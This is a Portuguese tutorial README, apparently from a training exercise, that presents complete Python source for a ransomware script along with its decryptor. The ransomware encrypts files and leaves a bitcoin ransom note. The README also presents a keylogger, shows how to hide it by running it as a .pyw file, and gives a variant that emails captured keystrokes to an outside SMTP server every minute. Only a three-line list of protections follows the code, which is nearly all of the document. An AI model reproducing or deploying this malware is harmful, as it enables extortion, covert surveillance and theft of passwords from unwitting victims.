# ransomware-keylogger

# Construindo o Ambiente - ransomware

### Instalar VSCode

### Instalar Python

### Criar uma subpasta no projeto, com os arquivos-alvo do ataque
**Colar um conteudo legivel nestes arquivos, para observar como a informação ficara durante o exercicio**

/testfiles
	dados_confidenciais.txt
	senhas.txt

# Iniciando o ataque
### Criar o código para criptografar os arquivos em um ambiente controlado:

**Arquivo ransomware.py**

`
from cryptography.fernet import Fernet
import os

# Gerar chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()

    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# Criptografar arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)

    with open(arquivo, "rb") as file:
        dados = file.read()

    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# Mensagem resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.TXT", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 1 bitcoin para o endereço XxXxX e envie o comprovante!\n")
        f.write("Após isso, a chave de recuperação dos dados será enviada")

# Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("testfiles")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransomware executado! Arquivo(s) criptografado(s)!")

if __name__=="__main__":
    main()
`

### Executar o arquivo
`python ./ransomware.py`


**Observe a criação do arquivo "LEIA ISSO.txt" na pasta principal e abra os arquivos na subpasta /testfiles para observar o seu conteudo após a critografia**

# Revertando a criptografia
### Crir o código da descriptografia
** Arquivo descriptografar.py**
`from cryptography.fernet import Fernet
import os
def carregar_chave():
    return open("chave.key", "rb").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

# Encontrar arquivos para descriptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("testfiles")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos descriptografados com sucesso!")

if __name__=="__main__":
    main()
`


# Keylogger

### Criar a pasta keylogger para o projeto no VSCode
### Definição dos requisitos do keylogger
**1- Ficar em execução em segundo plano**
**2- Toda vez que o usuario digitar uma tecla, o programa vai capturar a tecla**
**3- O que for digitato, será gravado em um arquivo .txt**
**4- O arquivo vai mostrar tudo o que foi digitado, de forma sequencial**


### Instalar a biblioteca pynput
`pip install pynput`


### criar o código
** keylogger.py **
`from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key):
    try:
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)

    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}]")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
`

### executar o código do keylogger
`python ./keylogger.py`

**Abra uma aplicação qualquer, capaz de receber texto, e digite qualquer coisa.**
**Abra o arquivo log.txt e observe se o conteudo corresponde ao que foi digitado no passo anterior**


### Tornando o keylogger invisivel para o usuário
** Renomear o arquivo, alterando a extenção .py para .pyw**
** Ao executar o arquivo .pyw, por padrão o Windows executa o script em segundo plano (background)**


### Enviando dados capturados remotamente ao atacante
** Crie uma conta de e-mail separada, exclusiva para testar este tipo de exercicio**

** Utilizando bibliotecas para envio de email **
`pip install secure-smtplib`

### Crie o código

** Arquivo keylogger_email.py**

`from pynput import keyboard
import smtplib
from email.mime.txt import MIMEText
from threading import Timer

log = ""

# Configuracoes email
EMAIL_ORIGEM = "demo@keylogger.com"
EMAIL_DESTINO = "demo0@keylogger.com"
EMAIL_PWD = "qazxsw edc vfrbrt"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP("smtp.keylgger.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, EMAIL_PWD)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("erro ao enviar", e)

    log = ""

    Timer(60, enviar_email).start()

def on_press(key):
    global log

    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log+="[<]"
        else:
            pass # Ignorar ctrl, shift, etc.

# iniciar o keylogger e envio automatico
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
`

### Executar o script
`python keylogger_email.py`

** Efetuar digitação em qualquer aplicação para gerar log de captura **
** Aguardar o recebimento de e-mails com o conteúdo capturado**

# Como se proteger?

** Utilizar **
**- antivirus: detectar programas e arquivos reconhecidos como suspeitos**
**- firewall: bloquear comunicação com destinos suspeitos/desconhecidos**
**- Detecção de comportamentos suspeitos**